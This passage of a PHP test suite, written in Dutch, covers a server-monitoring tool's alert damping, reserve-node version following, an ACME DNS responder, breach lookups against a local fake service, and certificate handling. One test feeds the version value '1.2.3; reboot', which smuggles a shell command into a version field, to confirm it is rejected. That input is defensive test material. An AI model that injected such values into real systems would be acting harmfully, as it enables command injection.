Advice::resetWindows();
ok(Advice::windowFor($nzWin, $nzH, $nzDay(0, '02:45')) !== null && Advice::windowFor($nzWin, $nzH, $nzDay(0, '12:00')) === null && Advice::windowFor($nzWide, $nzH, $nzDay(0, '02:45')) === null,
    'het venster geldt alleen rond dat tijdstip en alleen voor die check');
$nzWl = q("SELECT * FROM change_log WHERE kind = 'window' AND ref_id = ? ORDER BY id DESC LIMIT 1", [$nzW['id']])->fetch();
ok($nzWl && (int) $nzWl['auto'] === 1 && ChangeLog::canUndoRow($nzWl), 'het venster staat in het logboek en is terug te zetten');
ChangeLog::undo((int) $nzWl['id']);
ok(!q('SELECT 1 FROM maint_windows WHERE id = ?', [$nzW['id']])->fetchColumn() && (int) q('SELECT self_tune FROM checks WHERE id = ?', [$nzWin])->fetchColumn() === 0,
    'terugzetten: venster weg, en RzSense stelt die check niet meer zelf in');
$nzVl = q("SELECT id FROM change_log WHERE kind = 'check' AND ref_id = ? AND auto = 1 ORDER BY id DESC LIMIT 1", [$nzVal])->fetchColumn();
ChangeLog::undo((int) $nzVl);
ok(abs((float) q('SELECT warn_threshold FROM checks WHERE id = ?', [$nzVal])->fetchColumn() - 80.0) < 0.001, 'terugzetten: de oude warning terug');

// Negeren: niet meer zelf instellen
q("INSERT INTO advice (kind, ref_id, fp, data, created_at) VALUES ('value', ?, 'w99', '{}', ?)", [$nzWide, now()]);
Advice::decide((int) db()->lastInsertId(), false);
ok((int) q('SELECT self_tune FROM checks WHERE id = ?', [$nzWide])->fetchColumn() === 0, 'een ruisvoorstel negeren: die check stelt RzSense niet meer zelf in');

// Meldingen zonder check: dezelfde melding binnen de pauze telt als één
q('DELETE FROM noise_log');
q('DELETE FROM noise_keys');
$nzK = Noise::key('sys:test', 'Testmelding', 'iets 1');
ok(Noise::damp($nzK, 'Testmelding', 'test') === false && Noise::damp($nzK, 'Testmelding', 'test') === true, 'dezelfde melding: de eerste gaat uit, de tweede binnen 15 minuten niet');
$nzS = Notify::send('Testmelding', 'iets 1', ['channels' => ['pushover' => false, 'webpush' => false, 'email' => false, 'webhook' => false], 'damp' => $nzK]);
ok($nzS['push_skipped'] && str_contains(implode(' ', $nzS['errors']), 'gedempt'), 'via Notify: gedempt, met de reden');
save_setting('notify_damp_min', '0');
ok(Noise::damp($nzK, 'Testmelding', 'test') === false, 'pauze 0: dempen staat uit');
save_setting('notify_damp_min', '15');
$nzK2 = sha1(Noise::key('sys:x', 'Vaak', 'y'));
for ($i = 1; $i <= 6; $i++) {
    q("INSERT INTO noise_log (k, label, event, damped, at) VALUES (?, 'Vaak', 'x', 0, ?)", [$nzK2, date('Y-m-d H:i:s', time() - $i * 7200)]);
}
Noise::nightly();
ok((int) q('SELECT cooldown FROM noise_keys WHERE k = ?', [$nzK2])->fetchColumn() === 60, 'vaak dezelfde melding in een week: een langere pauze (60 minuten)');
Noise::nightly();
ok((int) q('SELECT cooldown FROM noise_keys WHERE k = ?', [$nzK2])->fetchColumn() === 120, 'de volgende nacht nog steeds: het dubbele (hooguit 6 uur)');

// Weekoverzicht en ochtendsamenvatting
$nzWk = Noise::week();
$nzLabels = array_column($nzWk['rows'], 'label');
ok($nzWk['alerts'] >= 18 && $nzWk['damped'] >= 1 && in_array('nz-unit – nz-wijd', $nzLabels, true) && in_array('Vaak', $nzLabels, true), 'Ruis deze week: totalen en de lawaaimakers (checks en meldingen zonder check)');
$nzRow = array_values(array_filter($nzWk['rows'], static fn($r) => $r['label'] === 'nz-unit – nz-slim'))[0] ?? null;
ok($nzRow && $nzRow['at'] !== null && $nzRow['did'] !== null, 'bij een lawaaimaker: het tijdstip en wat RzSense deed');
ok((bool) array_filter(Brief::facts(), static fn($f) => $f['k'] === 'noise' && str_contains($f['t'], 'gedempt')), 'in de ochtendsamenvatting: ruis deze week');

foreach ($nzOld as $nzK => $nzV) {
    save_setting($nzK, $nzV);
}
q("DELETE FROM change_log WHERE (kind = 'check' AND ref_id IN (?, ?, ?, ?)) OR kind = 'window'", [$nzWide, $nzWin, $nzSm, $nzVal]);
q('DELETE FROM advice WHERE ref_id IN (?, ?, ?, ?)', [$nzWide, $nzWin, $nzSm, $nzVal]);
q("DELETE FROM maint_windows WHERE scope = 'check' AND ref_id IN (?, ?, ?, ?)", [$nzWide, $nzWin, $nzSm, $nzVal]);
q('DELETE FROM noise_log');
q('DELETE FROM noise_keys');
q('DELETE FROM hosts WHERE id = ?', [$nzH]);
Advice::resetWindows();
AdviceHub::forget();

section('Reserve volgt de versie van de hoofdserver (1.385.0)');
$rfOld = [];
foreach (['reserve_role', 'reserve_key', 'reserve_follow', 'reserve_follow_min', 'reserve_follow_state', 'reserve_version', 'reserve_ver_seen', 'reserve_ver_since', 'reserve_status'] as $rfK) {
    $rfOld[$rfK] = setting($rfK, '');
}
$rfOther = RZMON_VERSION === '9.9.9' ? '9.9.8' : '9.9.9';
ok(Reserve::follow(['version' => RZMON_VERSION, 'follow' => ['on' => true, 'min' => 30, 'since' => time() - 9999]]) === null && setting('reserve_follow_state', '') === '',
    'dezelfde versie: niets te volgen');
ok(Reserve::follow(['version' => $rfOther, 'follow' => ['on' => false, 'min' => 30, 'since' => time() - 9999]]) === null, 'volgen uit (op de hoofdserver): niets');
ok(Reserve::follow(['version' => '1.2.3; reboot', 'follow' => ['on' => true, 'min' => 0, 'since' => 0]]) === null, 'een vreemd versienummer: niets');
$rfMsg = (string) Reserve::follow(['version' => $rfOther, 'follow' => ['on' => true, 'min' => 30, 'since' => time() - 60]]);
$rfSt = json_decode((string) setting('reserve_follow_state', ''), true);
ok(($rfSt['state'] ?? '') === 'wait' && str_contains($rfMsg, '30 minuten') && str_contains($rfMsg, $rfOther), 'binnen de wachttijd: wachten, met het tijdstip');
$rfMsg = (string) Reserve::follow(['version' => $rfOther, 'follow' => ['on' => true, 'min' => 30, 'since' => time() - 3600]]);
$rfSt = json_decode((string) setting('reserve_follow_state', ''), true);
ok(in_array($rfSt['state'] ?? '', ['asked', 'error'], true) && ($rfSt['to'] ?? '') === $rfOther, 'na de wachttijd: bijwerken aangevraagd (of een duidelijke reden waarom het hier niet kan)');
if (($rfSt['state'] ?? '') === 'error') {
    ok(str_contains($rfMsg, 'niet zelf bijwerken'), 'kan het niet: dat staat er, met de reden');
}
save_setting('reserve_role', 'primary');
save_setting('reserve_key', str_repeat('ab', 32));
save_setting('reserve_version', $rfOther);
save_setting('reserve_status', json_encode(['follow' => ['state' => 'wait', 'to' => RZMON_VERSION, 'msg' => 'wacht even']]));
$rfFs = Reserve::followState();
ok($rfFs !== null && $rfFs['on'] === true && $rfFs['min'] === 30 && $rfFs['choices'] === [0, 30, 120, 1440] && $rfFs['text'] === 'wacht even' && $rfFs['ok'] === true,
    'op de hoofdserver: schakelaar, wachttijd en de stand van de reserve');
$rfSum = Reserve::summary();
ok($rfSum !== null && $rfSum['level'] !== 'warn' && in_array('wacht even', $rfSum['why'], true), 'tijdens het volgen: geen waarschuwing voor de andere versie');
$rfSince = Reserve::versionSince();
ok($rfSince > 0 && Reserve::versionSince() === $rfSince, 'sinds wanneer deze versie draait: één keer vastgelegd');
ok(Updater::how() !== '' && Updater::agentHelper() === null, 'geen container: geen agent als hulpdienst');
// 1.397.1: een versie die nog niet in de (dagelijkse) lijst staat: eerst opnieuw kijken, maar hooguit eens per 5 minuten
$ucOld = (string) setting('update_cache', '');
save_setting('update_cache', json_encode(['checked_at' => time() - 7200, 'latest' => RZMON_VERSION, 'versions' => [['version' => RZMON_VERSION]]]));
$ucR = Updater::request(false, 'test', '9.9.9');
$ucAt = (int) (json_decode((string) setting('update_cache', ''), true)['checked_at'] ?? 0);
ok(is_string($ucR) && $ucAt >= time() - 60, 'onbekende versie: de lijst met versies wordt eerst opnieuw opgehaald');
save_setting('update_cache', json_encode(['checked_at' => time() - 60, 'latest' => RZMON_VERSION, 'versions' => [['version' => RZMON_VERSION]]]));
Updater::request(false, 'test', '9.9.9');
$ucAt2 = (int) (json_decode((string) setting('update_cache', ''), true)['checked_at'] ?? 0);
ok($ucAt2 <= time() - 55, 'net gekeken: niet opnieuw ophalen (hooguit eens per 5 minuten)');
save_setting('update_cache', $ucOld);
foreach ($rfOld as $rfK => $rfV) {
    if ($rfV === '') {
        q('DELETE FROM settings WHERE name = ?', [$rfK]);   // er was niets: weer niets (anders telt "leeg" als ingesteld)
    } else {
        save_setting($rfK, $rfV);
    }
}
unset($GLOBALS['rz_settings']);   // opnieuw lezen

section("Let's Encrypt via DNS (1.389.0)");
$adZone = AcmeDns::zone('Reserve.Voorbeeld.nl');
ok($adZone === '_acme-challenge.reserve.voorbeeld.nl' && LetsEncrypt::defaultNs('reserve.voorbeeld.nl') === 'acme.voorbeeld.nl' && LetsEncrypt::defaultNs('voorbeeld.nl') === 'acme.voorbeeld.nl',
    'DNS: de naam voor Let\'s Encrypt en de standaardnaam van de DNS-server');
$adQ = AcmeDns::parseQuery(AcmeDns::query('_ACME-challenge.reserve.voorbeeld.nl', 16, 4242));
ok($adQ !== null && $adQ['qname'] === $adZone && $adQ['qtype'] === 16 && $adQ['id'] === 4242, 'DNS: een vraag lezen (hoofdletters door elkaar mag)');
$adA = AcmeDns::respond($adQ, $adZone, 'acme.voorbeeld.nl', ['code_abc-123', 'tweede']);
ok(AcmeDns::parseTxt($adA) === ['code_abc-123', 'tweede'] && (ord($adA[2]) & 0x04) === 0x04 && (ord($adA[3]) & 0x0F) === 0,
    'DNS: TXT-records met de codes, gezaghebbend (AA), zonder fout');
ok(substr($adA, 12, strlen($adQ['question'])) === $adQ['question'], 'DNS: de vraag komt letterlijk terug (zoals resolvers met 0x20 eisen)');
$adO = AcmeDns::respond(AcmeDns::parseQuery(AcmeDns::query('google.com', 1, 7)), $adZone, 'acme.voorbeeld.nl', ['x']);
$adS = AcmeDns::respond(AcmeDns::parseQuery(AcmeDns::query('a.' . $adZone, 16, 8)), $adZone, 'acme.voorbeeld.nl', ['x']);
$adN = AcmeDns::respond(AcmeDns::parseQuery(AcmeDns::query($adZone, 1, 9)), $adZone, 'acme.voorbeeld.nl', ['x']);
ok((ord($adO[3]) & 0x0F) === 5 && AcmeDns::parseTxt($adO) === [], 'DNS: elke andere naam wordt geweigerd (REFUSED)');
ok((ord($adS[3]) & 0x0F) === 3 && (ord($adN[3]) & 0x0F) === 0 && unpack('n', substr($adN, 6, 2))[1] === 0 && unpack('n', substr($adN, 8, 2))[1] === 1,
    'DNS: een naam eronder bestaat niet (NXDOMAIN); een ander type op de naam: leeg antwoord met SOA (NODATA)');
ok(AcmeDns::parseQuery("\x00\x01\x81\x00\x00\x01\x00\x00\x00\x00\x00\x00\x00\x00\x10\x00\x01") === null && AcmeDns::parseQuery('kort') === null
    && AcmeDns::parseQuery(substr(AcmeDns::query($adZone, 16, 1), 0, 20)) === null, 'DNS: antwoorden, afgekapte en te korte berichten worden genegeerd');
ok(str_contains(LetsEncrypt::explain('DNS problem: NXDOMAIN looking up TXT for _acme-challenge.rz.nl', 'rz.nl', 'dns')[0], 'NS-record')
    && str_contains(LetsEncrypt::explain('DNS problem: SERVFAIL looking up TXT for _acme-challenge.rz.nl', 'rz.nl', 'dns')[0], 'geen antwoord')
    && str_contains(LetsEncrypt::explain('Incorrect TXT record "x" found', 'rz.nl', 'dns')[0], 'TXT-record'), 'DNS: fouten van Let\'s Encrypt in gewone taal');
section('Datalekken via XposedOrNot (1.387.0)');
$xoPort = 18000 + random_int(0, 900);
$xoProc = proc_open([PHP_BINARY, '-S', "127.0.0.1:$xoPort", __DIR__ . '/../fixtures/xon_fake.php'], [1 => ['file', '/dev/null', 'w'], 2 => ['file', '/dev/null', 'w']], $xoPipes);
usleep(400000);
$xoOld = ['hibp_enabled' => setting('hibp_enabled', ''), 'xon_enabled' => setting('xon_enabled', ''), 'hibp_key' => setting('hibp_key', ''), 'xon_catalog_at' => setting('xon_catalog_at', ''),
    'hibp_emails' => setting('hibp_emails', ''), 'xon_wait_until' => setting('xon_wait_until', ''), 'hibp_last_error' => setting('hibp_last_error', '')];
$GLOBALS['sm_config']['xon_url'] = "http://127.0.0.1:$xoPort/v1";
save_setting('hibp_key', '');
save_setting('xon_enabled', '0');
ok(!Hibp::emailsOn(), 'zonder sleutel en zonder XposedOrNot: geen e-mailcontrole');
save_setting('xon_enabled', '1');
save_setting('xon_catalog_at', '');
ok(Hibp::emailsOn() && Hibp::xonOn() && !Hibp::hasKey(), 'XposedOrNot aan: e-mailadressen ook zonder HIBP-sleutel');
q("INSERT IGNORE INTO hibp_catalog (name, title, domain, data_classes, fetched_at) VALUES ('LinkedIn', 'LinkedIn (HIBP)', 'linkedin.com', '[\"Passwords\"]', NOW())");
q("DELETE FROM hibp_breaches WHERE email IN ('lek@voorbeeld.test', 'schoon@voorbeeld.test')");
q("DELETE FROM hibp_emails WHERE email IN ('lek@voorbeeld.test', 'schoon@voorbeeld.test')");
ok(Hibp::checkEmail('lek@voorbeeld.test', 'list') === '', 'een adres controleren bij XposedOrNot');
$xoB = q("SELECT name FROM hibp_breaches WHERE email = 'lek@voorbeeld.test' ORDER BY name")->fetchAll(PDO::FETCH_COLUMN);
ok($xoB === ['Adobe', 'LinkedIn', 'MCBans'], 'de lekken: een naam die HIBP al kent wordt niet dubbel, een rare naam niet overgenomen (' . implode(',', $xoB) . ')');
$xoC = q("SELECT * FROM hibp_catalog WHERE name = 'Adobe'")->fetch();
ok($xoC && $xoC['domain'] === 'adobe.com' && $xoC['breach_date'] === '2013-10-01' && in_array('Passwords', json_decode((string) $xoC['data_classes'], true), true)
    && !str_contains((string) $xoC['description'], '<b>'), 'de gegevens van het lek uit de lijst van XposedOrNot (zonder HTML)');
ok(q("SELECT title FROM hibp_catalog WHERE name = 'LinkedIn'")->fetchColumn() === 'LinkedIn (HIBP)', 'een lek dat HIBP al kent, blijft zoals het was');
ok(Hibp::checkEmail('schoon@voorbeeld.test', 'list') === '' && !q("SELECT 1 FROM hibp_breaches WHERE email = 'schoon@voorbeeld.test'")->fetchColumn()
    && q("SELECT checked_at FROM hibp_emails WHERE email = 'schoon@voorbeeld.test'")->fetchColumn(), 'niet gevonden: gecontroleerd, geen lekken');
ok(Hibp::checkEmail('traag@voorbeeld.test', 'list') === 'rate' && (int) setting('xon_wait_until', '0') > time(), 'te snel (429): even wachten');
save_setting('xon_wait_until', '0');
$GLOBALS['sm_config']['xon_url'] = 'http://127.0.0.1:1/v1';
ok(str_contains(Hibp::checkEmail('schoon@voorbeeld.test', 'list'), 'XposedOrNot'), 'niet bereikbaar: de fout met de naam van de bron');
proc_terminate($xoProc);
unset($GLOBALS['sm_config']['xon_url']);
q("DELETE FROM hibp_breaches WHERE email IN ('lek@voorbeeld.test', 'schoon@voorbeeld.test')");
q("DELETE FROM hibp_emails WHERE email IN ('lek@voorbeeld.test', 'schoon@voorbeeld.test', 'traag@voorbeeld.test')");
foreach ($xoOld as $xoK => $xoV) {
    if ($xoV === '') {
        q('DELETE FROM settings WHERE name = ?', [$xoK]);
    } else {
        save_setting($xoK, $xoV);
    }
}
unset($GLOBALS['rz_settings']);

section('Certificaten (SSL/TLS) (1.388.0)');
[$ctCrt, $ctKey] = OwnCert::generate(['rz.voorbeeld.nl', '*.voorbeeld.nl'], 90);
[$ctCrt2, $ctKey2] = OwnCert::generate(['ander.voorbeeld.org'], 90);
$ctP = Certs::parse(['pem' => $ctCrt, 'key' => $ctKey]);
ok($ctP['info']['names'] === ['rz.voorbeeld.nl', '*.voorbeeld.nl'] && $ctP['info']['to'] > time() + 80 * 86400 && $ctP['info']['self'] && $ctP['info']['pin'] !== '',
    'PEM: certificaat en sleutel gelezen, met de namen en de geldigheid');
ok(!array_filter($ctP['warn'], static fn($w) => str_contains($w, 'keten')), 'zelf ondertekend: geen waarschuwing over een ontbrekende keten');
$ctErr = static function (array $in): string {
    try {
        Certs::parse($in);
        return '';
    } catch (InvalidArgumentException $e) {
        return $e->getMessage();
    }
};
ok(str_contains($ctErr(['pem' => $ctCrt, 'key' => $ctKey2]), 'hoort niet'), 'een sleutel die er niet bij hoort: geweigerd');
ok(str_contains($ctErr(['pem' => $ctCrt]), 'Geen sleutel'), 'zonder sleutel: geweigerd');
ok(str_contains($ctErr(['pem' => 'geen certificaat', 'key' => $ctKey]), 'Geen certificaat'), 'zonder certificaat: geweigerd');
ok(str_contains($ctErr(['pem' => str_repeat('x', 210000)]), '200 kB'), 'te groot: geweigerd');
openssl_pkey_export(openssl_pkey_get_private($ctKey), $ctEnc, 'geheim');
ok(Certs::parse(['pem' => $ctCrt, 'key' => $ctEnc, 'pass' => 'geheim'])['info']['sha256'] === $ctP['info']['sha256'] && str_contains($ctErr(['pem' => $ctCrt, 'key' => $ctEnc, 'pass' => 'fout']), 'wachtwoord'),
    'een versleutelde sleutel met het wachtwoord (en een fout wachtwoord: geweigerd)');
openssl_pkcs12_export($ctCrt, $ctPfx, $ctKey, 'pfx-geheim');
$ctPP = Certs::parse(['pfx' => base64_encode($ctPfx), 'pass' => 'pfx-geheim']);
ok($ctPP['info']['sha256'] === $ctP['info']['sha256'] && !str_contains($ctPP['key'], 'ENCRYPTED') && str_contains($ctErr(['pfx' => base64_encode($ctPfx), 'pass' => 'fout']), 'PFX'),
    'PFX met wachtwoord gelezen (de sleutel komt eruit zonder wachtwoord; fout wachtwoord: geweigerd)');
ok(Certs::covers(['rz.voorbeeld.nl'], 'rz.voorbeeld.nl') && Certs::covers(['*.voorbeeld.nl'], 'beheer.voorbeeld.nl') && !Certs::covers(['*.voorbeeld.nl'], 'a.b.voorbeeld.nl')
    && !Certs::covers(['*.voorbeeld.nl'], 'voorbeeld.nl') && !Certs::covers(['rz.voorbeeld.nl'], 'ander.nl'), 'namen en wildcards: alleen wat echt past');

// Toevoegen, koppelen en verwijderen (in een eigen map, zoals in de container)
$ctDir = sys_get_temp_dir() . '/rzcerts-' . bin2hex(random_bytes(4));
$GLOBALS['sm_config']['certs_dir'] = $ctDir;
$ctOld = ['cert_admin' => setting('cert_admin', ''), 'cert_agents' => setting('cert_agents', ''), 'admin_url' => setting('admin_url', ''), 'certs_warn_day' => setting('certs_warn_day', ''), 'certs_last' => setting('certs_last', '')];
q('DELETE FROM certs');
$ctU = Certs::upload(['label' => 'test wildcard', 'pem' => $ctCrt, 'key' => $ctKey], 'tester');
$ctId = (int) $ctU['id'];
$ctF = Certs::files($ctId);
ok($ctU['ok'] && $ctF && (fileperms($ctF['key']) & 0777) === 0600 && Certs::row($ctId)['state'] === 'ready' && !str_contains((string) json_encode(Certs::row($ctId)), 'PRIVATE'),
    'toevoegen: bestanden neergezet, de sleutel alleen voor de eigenaar en nooit in de database');
ok(!str_contains((string) json_encode(Certs::overview()), 'PRIVATE KEY') && Certs::overview()['uploads'][0]['label'] === 'test wildcard', 'het overzicht laat het zien, zonder sleutel');
save_setting('admin_url', '');
$ctB = Certs::bind('admin', "up:$ctId", 'tester');
ok(!$ctB['ok'] && str_contains($ctB['error'], 'beheeradres'), 'koppelen aan de beheerpagina zonder beheeradres: eerst het beheeradres');
save_setting('admin_url', 'https://beheer.ander.org');
$ctB = Certs::bind('admin', "up:$ctId", 'tester');
ok(!$ctB['ok'] && str_contains($ctB['error'], 'niet voor beheer.ander.org'), 'een certificaat dat niet voor het domein is: geweigerd');
save_setting('admin_url', 'https://rz.voorbeeld.nl');
save_setting('cert_admin', 'own');
$ctB = Certs::bind('admin', "up:$ctId", 'tester');
ok(!$ctB['ok'] && setting('cert_admin', '') === 'own', 'mislukt toepassen (geen webserver hier): de vorige keuze blijft');
save_setting('cert_admin', "up:$ctId");
$ctO = Certs::adminOverride();
ok(is_array($ctO) && $ctO['domain'] === 'rz.voorbeeld.nl' && $ctO['cert'] === $ctF['cert'], 'gekoppeld aan de beheerpagina: Let\'s Encrypt koppelt dan dit certificaat');
save_setting('cert_admin', 'own');
ok(Certs::adminOverride() === false, 'geen domeincertificaat: de virtuele host weg');
save_setting('cert_admin', "up:$ctId");
$ctD = Certs::delete($ctId, 'tester');
ok(!$ctD['ok'] && str_contains($ctD['error'], 'gekoppeld') && is_file($ctF['cert']), 'een gekoppeld certificaat verwijderen: geweigerd');
ok(!Certs::bind('admin', 'iets', 'tester')['ok'] && !Certs::bind('agents', 'le', 'tester')['ok'] && !Certs::bind('x', 'own', 'tester')['ok'], 'onbekende keuzes: geweigerd');
save_setting('cert_admin', '');
ok(Certs::delete($ctId, 'tester')['ok'] && !is_file($ctF['cert']) && Certs::row($ctId) === null, 'niet gekoppeld: verwijderd, met de bestanden');

// Via de hulpdienst: de webpagina zet het neer in de hulpmap, de hulpdienst controleert opnieuw en zet het op de vaste plek
$ctIn = sys_get_temp_dir() . '/rzcerts-in-' . bin2hex(random_bytes(4));
$GLOBALS['sm_config']['certs_inbox'] = $ctIn;
foreach ([[$ctCrt, 'ok'], [$ctCrt2, 'veranderd']] as [$ctPem, $ctCase]) {
    q("INSERT INTO certs (label, sha256, state, created_at) VALUES ('via hulpdienst', ?, 'staged', ?)", [$ctP['info']['sha256'], now()]);
    $ctHid = (int) db()->lastInsertId();
    @mkdir("$ctIn/$ctHid", 0700, true);
    file_put_contents("$ctIn/$ctHid/fullchain.pem", $ctPem);
    file_put_contents("$ctIn/$ctHid/key.pem", $ctCase === 'ok' ? $ctKey : $ctKey2);
    $ctH = Certs::helper('cert_install', ['id' => $ctHid], 'tester');
    if ($ctCase === 'ok') {
        ok($ctH['ok'] && Certs::row($ctHid)['state'] === 'ready' && is_file("$ctDir/$ctHid/key.pem") && !is_dir("$ctIn/$ctHid"), 'hulpdienst: opnieuw gecontroleerd, op de vaste plek gezet, de map in de hulpmap weg');
    } else {
        ok(!$ctH['ok'] && Certs::row($ctHid)['state'] === 'error' && !is_file("$ctDir/$ctHid/key.pem") && !is_dir("$ctIn/$ctHid"), 'hulpdienst: een certificaat dat onderweg veranderd is, wordt niet neergezet');
    }
    Certs::helperDelete($ctHid, 'tester');
}
unset($GLOBALS['sm_config']['certs_inbox']);
@rmdir($ctIn);

// Koppelen aan de agents: het eigen certificaat van RzSense wordt vervangen (geen vastgezette agents: meteen), en terug
$ctSsl = sys_get_temp_dir() . '/rzssl-' . bin2hex(random_bytes(4));
mkdir($ctSsl, 0700);
file_put_contents("$ctSsl/door.crt", $ctCrt2);
file_put_contents("$ctSsl/door.key", $ctKey2);
$ctCfgOld = array_intersect_key($GLOBALS['sm_config'], array_flip(['ssl_cert', 'ssl_key', 'ssl_reload']));
$GLOBALS['sm_config'] = array_merge($GLOBALS['sm_config'], ['ssl_cert' => "$ctSsl/door.crt", 'ssl_key' => "$ctSsl/door.key", 'ssl_reload' => 'true']);
$ctOldNext = setting('own_cert_next', '');
$ctA = Certs::upload(['label' => 'voor de agents', 'pem' => $ctCrt, 'key' => $ctKey], 'tester');
$ctAid = (int) $ctA['id'];
$ctR = Certs::bind('agents', "up:$ctAid", 'tester');
ok($ctR['ok'] && trim((string) file_get_contents("$ctSsl/door.crt")) === trim($ctCrt) && is_file("$ctSsl/door.crt.custom") && setting('cert_agents', '') === "up:$ctAid"
    && in_array('agents', Certs::usedBy($ctAid), true), 'agents: het eigen certificaat is nu in gebruik (geen vastgezette agents: meteen gewisseld), en onthouden');
ok(!Certs::delete($ctAid, 'tester')['ok'], 'in gebruik voor de agents: niet te verwijderen');
$ctR = Certs::bind('agents', 'own', 'tester');
ok($ctR['ok'] && trim((string) file_get_contents("$ctSsl/door.crt")) !== trim($ctCrt) && !is_file("$ctSsl/door.crt.custom") && setting('cert_agents', '') === 'own',
    'terug naar een eigen certificaat van RzSense: een nieuw certificaat, de markering weg');
ok(Certs::delete($ctAid, 'tester')['ok'], 'niet meer in gebruik: te verwijderen');
foreach (['ssl_cert', 'ssl_key', 'ssl_reload'] as $ctK) {
    unset($GLOBALS['sm_config'][$ctK]);
}
$GLOBALS['sm_config'] = array_merge($GLOBALS['sm_config'], $ctCfgOld);
save_setting('own_cert_next', $ctOldNext);
array_map('unlink', glob("$ctSsl/*") ?: []);
@rmdir($ctSsl);

// 1.393.0: altijd maar één actieve node; na hoeveel minuten overnemen stel je zelf in; terug na 10 minuten
$anOld = [];
foreach (['reserve_role', 'reserve_key', 'reserve_status', 'reserve_seen', 'reserve_takeover_min', 'reserve_state', 'reserve_snap_at', 'reserve_primary_down_since', 'reserve_notify', 'reserve_handover'] as $k) {
    $anOld[$k] = setting($k, '');
}
save_setting('reserve_role', 'primary');
save_setting('reserve_key', bin2hex(random_bytes(32)));
save_setting('reserve_handover', '');
save_setting('reserve_status', (string) json_encode(['state' => 'active']));
save_setting('reserve_seen', now());
$anOn = Reserve::peerActive() && Reserve::passive();
save_setting('reserve_seen', date('Y-m-d H:i:s', time() - 600));
$anStill = Reserve::peerActive();   // 1.398.1: na 10 minuten zonder contact nog steeds weigeren
save_setting('reserve_seen', date('Y-m-d H:i:s', time() - 1200));
$anStale = Reserve::peerActive();
save_setting('reserve_seen', now());
save_setting('reserve_status', (string) json_encode(['state' => 'standby']));
$anStandby = Reserve::peerActive() || Reserve::passive();
ok($anOn && $anStill && !$anStale && !$anStandby, 'actieve node: de hoofdserver neemt niets aan zolang de reserve actief is; pas na 15 minuten zonder contact of als hij stand-by is weer wel');
$anT = time();
ok(!Reserve::backDue($anT - 300, 6, $anT) && !Reserve::backDue($anT - 700, 1, $anT) && Reserve::backDue($anT - 600, 2, $anT) && Reserve::backDue($anT - 660, 11, $anT),
    'Standby: teruggeven na 10 minuten aan één stuk bereikbaar (in tijd, niet in aantal keren contact), met minstens twee keer contact');
save_setting('reserve_takeover_min', '');
$anDef = Reserve::takeoverAfter();
$anBad = Reserve::setTakeoverMin(0);
$anOk = Reserve::setTakeoverMin(12);
ok($anDef === 300 && is_string($anBad) && $anOk === null && Reserve::takeoverAfter() === 720 && Reserve::overview()['takeover_min'] === 12
    && (new ReflectionClassConstant('Reserve', 'BACK_AFTER'))->getValue() === 10, 'actieve node: overnemen na 1-30 minuten (zelf in te stellen, standaard 5); teruggeven na 10 minuten');
save_setting('reserve_role', 'reserve');
save_setting('reserve_state', '');
$anTake = new ReflectionMethod('Reserve', 'takeTakeoverMin');
$anTake->invoke(null, ['takeover_min' => 7]);
$anTake->invoke(null, ['takeover_min' => 99]);
$an7 = setting('reserve_takeover_min');
save_setting('reserve_snap_at', (string) time());
save_setting('reserve_primary_down_since', date('Y-m-d H:i:s', time() - 8 * 60));
Reserve::agentArrived(true);
ok($an7 === '7' && Reserve::active(), 'actieve node: de reserve krijgt de minuten van de hoofdserver en neemt pas daarna over');
foreach ($anOld as $k => $v) {
    save_setting($k, (string) $v);
}

// 1.392.0: servers buiten het lokale netwerk gebruiken het externe adres (Externe URL, anders het beheeradres)
$apOld = [$GLOBALS['sm_config']['external_url'] ?? null, setting('trusted_networks', ''), $_SERVER['REMOTE_ADDR'] ?? null, setting('reserve_agent_url_ext', ''), setting('reserve_agent_url', '')];
save_setting('trusted_networks', "192.168.2.0/24\n10.0.0.0/8");
$GLOBALS['sm_config']['external_url'] = 'https://rz.voorbeeld.nl/';
$_SERVER['REMOTE_ADDR'] = '192.168.2.50';
$apIn = AgentPlace::info(['agent_ip' => '192.168.2.9', 'address' => '']);
$apOut = AgentPlace::info(['agent_ip' => '86.85.1.2', 'address' => '']);
$apAddr = AgentPlace::info(['agent_ip' => '', 'address' => '8.8.4.4']);
$apNewIn = AgentPlace::info(null);
$_SERVER['REMOTE_ADDR'] = '86.85.1.3';
$apNewOut = AgentPlace::info(null);
$apAdv = AgentPlace::advise(['agent_ip' => '86.85.1.2', 'agent_url' => 'https://192.168.2.207', 'agent_url_want' => '']);
$apAdvDone = AgentPlace::advise(['agent_ip' => '86.85.1.2', 'agent_url' => 'https://rz.voorbeeld.nl', 'agent_url_want' => '']);
$apAdvWant = AgentPlace::advise(['agent_ip' => '86.85.1.2', 'agent_url' => 'https://192.168.2.207', 'agent_url_want' => 'https://RZ.voorbeeld.nl/']);
$apAdvIn = AgentPlace::advise(['agent_ip' => '10.1.2.3', 'agent_url' => 'https://192.168.2.207', 'agent_url_want' => '']);
$GLOBALS['sm_config']['external_url'] = '';
$apNoExt = AgentPlace::info(['agent_ip' => '86.85.1.2', 'address' => '']);
$apBad = Reserve::setAgentUrl('', 'geen-adres');
ok($apIn['auto'] === 'internal' && $apIn['why'] === 'host_inside' && $apOut['auto'] === 'external' && $apOut['why'] === 'host'
    && $apOut['external'] === 'https://rz.voorbeeld.nl' && $apAddr['auto'] === 'external' && $apAddr['ip'] === '8.8.4.4'
    && $apNewIn['why'] === 'browser_inside' && $apNewOut['auto'] === 'external' && $apNewOut['why'] === 'browser'
    && AgentPlace::outsideIp('127.0.0.1') === false && AgentPlace::outsideIp('geen-ip') === null
    && $apAdv === 'https://rz.voorbeeld.nl' && $apAdvDone === null && $apAdvWant === null && $apAdvIn === null
    && ($apNoExt['why'] === 'no_external' || $apNoExt['external'] === Https::adminUrl()) && is_string($apBad),
    'intern/extern: een server buiten je netwerk (of nieuw, met RzSense van buiten geopend) krijgt het externe adres; advies alleen als hij het nog niet gebruikt');
$GLOBALS['sm_config']['external_url'] = $apOld[0];
save_setting('trusted_networks', $apOld[1]);
$_SERVER['REMOTE_ADDR'] = $apOld[2];
save_setting('reserve_agent_url_ext', $apOld[3]);
save_setting('reserve_agent_url', $apOld[4]);

// 1.391.0: post-quantum: de uitkomst van de dagelijkse test wordt een dag bewaard (geen openssl bij elk overzicht)
$pqOld = setting('https_pq', '');
save_setting('https_pq', (string) json_encode(['state' => 'pq', 'fallback' => true, 'port' => 8443, 'at' => time() - 60]));
$pqA = Https::pq();
save_setting('https_pq', (string) json_encode(['state' => 'pq', 'fallback' => true, 'port' => 8443, 'at' => time() - 90000]));
$pqB = Https::pq();
save_setting('https_pq', $pqOld);
